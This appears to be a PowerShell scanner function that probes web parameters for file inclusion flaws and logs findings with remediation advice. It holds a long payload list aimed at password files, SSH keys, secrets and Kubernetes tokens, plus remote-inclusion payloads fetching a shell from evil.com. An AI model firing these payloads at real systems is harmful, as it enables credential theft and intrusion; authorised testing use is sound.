function Invoke-LFITest {
    param([string]$Url,[string]$Domain)
    Write-Log "Testing LFI/RFI (advanced vectors)..." "Gray" "*"
    $parsed = try { [System.Uri]$Url } catch { return }; $query = $parsed.Query
    $baseUrl = $Url.Split('?')[0]
    if ($query) {
        $params = @{}; ($query.TrimStart('?') -split '&') | %{$kv=$_-split '=',2;if($kv.Count-eq2){$params[$kv[0]]=[System.Net.WebUtility]::UrlDecode($kv[1])}}
        $lfi = @(
            'C:\Windows\win.ini','/etc/passwd','/etc/shadow',
            '/proc/self/environ','C:\boot.ini','C:\Windows\System32\drivers\etc\hosts',
            '/etc/issue','/etc/hosts','/etc/nginx/nginx.conf','/etc/apache2/apache2.conf',
            '/etc/httpd/conf/httpd.conf','C:\inetpub\wwwroot\web.config','C:\Windows\System32\inetsrv\config\applicationHost.config',
            '../etc/passwd','../../etc/passwd','../../../etc/passwd','../../../../etc/passwd',
            '..%252f..%252f..%252fetc%252fpasswd','..%25252f..%25252f..%25252fetc%25252fpasswd',
            '..\..\..\windows\win.ini','..%5c..%5c..%5cwindows%5cwin.ini',
            '/etc/passwd%00','../../../etc/passwd%00','C:\Windows\win.ini%00',
            'php://filter/convert.base64-encode/resource=index.php','php://filter/convert.base64-encode/resource=config.php',
            'php://filter/string.rot13/resource=/etc/passwd','php://filter/zlib.deflate/convert.base64-encode/resource=/etc/passwd',
            'php://input','php://filter/convert.base64-encode/resource=/proc/self/environ',
            '/proc/self/fd/0','/proc/self/fd/1','/proc/self/fd/2',
            'file:///etc/passwd','file:///C:/Windows/win.ini',
            '/var/log/apache2/access.log','/var/log/apache2/error.log','/var/log/nginx/access.log',
            '/var/log/httpd/error_log','C:\inetpub\logs\LogFiles\W3SVC1\u_ex%20.log',
            '/var/www/html/index.php','/var/www/config/database.php',
            'C:\Program Files\MariaDB 10.0\data\mysql\user.MYD','/home/vagrant/.ssh/id_rsa',
            '/root/.ssh/id_rsa','/etc/ssh/sshd_config','/etc/passwd%2500',
            '....//....//....//etc/passwd','....\/....\/....\/windows/win.ini',
            '..;/..;/..;/etc/passwd','..//..//..//etc/passwd',
            'php://filter/convert.base64-encode/resource=/etc/php/7.0/apache2/php.ini',
            '/proc/self/status','/proc/self/cmdline','/.env','/etc/ldap/ldap.conf',
            '/etc/my.cnf','/etc/mysql/my.cnf','C:\Windows\php.ini',
            'php://filter/convert.base64-encode/resource=../includes/config',
            '/proc/net/tcp','/proc/net/fib_trie',
            '/var/run/secrets/kubernetes.io/serviceaccount/token',
            'php://filter/convert.base64-encode/resource=/etc/kubernetes/admin.conf'
        )
        foreach ($pname in $params.Keys) { foreach ($l in $lfi) {
            $testUrl = "$baseUrl?$pname=$([System.Net.WebUtility]::UrlEncode($l))"
            try { $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 10; if ($resp -and $resp.Content) {
                $c = $resp.Content
                $found = $false
                if ($c -match '(root:.*:0:0:|\[extensions\]|Boot Loader|PATH=|USER=|DB_HOST|DB_PASSWORD|DB_USER|<?php|<?=|<html|<head|<script)') { $found = $true }
                elseif ($l -match 'base64-encode' -and $c -match '^[A-Za-z0-9+/]+={0,2}$') { $found = $true }
                if ($found) { Write-Log "LFI in ${pname}: $l" "Red" "!"; $null = Add-Finding -Type "Local File Inclusion" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "LFI in ${pname}" -Detail "File content: $($c.Substring(0,[Math]::Min(100,$c.Length)))" -Recommendation "Validate file paths; use allowlisted paths" -Confidence 85; break } } } catch {} } }
    }
    $rfi = @('http://evil.com/shell.txt?','http://127.0.0.1/shell.php?','https://raw.githubusercontent.com/evil/shell.txt?')
    if ($query) { foreach ($pname in $params.Keys) { foreach ($r in $rfi) {
        $testUrl = "$baseUrl?$pname=$([System.Net.WebUtility]::UrlEncode($r))"
        try { $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 10; if ($resp -and $resp.Content -match '(?i)(<?php|shell_exec|system\()') { Write-Log "RFI in ${pname}: $r" "Red" "!"; $null = Add-Finding -Type "Remote File Inclusion" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "RFI in ${pname}" -Detail "Remote file included in response" -Recommendation "Disable allow_url_include; validate input" -Confidence 75; break } } catch {} } }
}
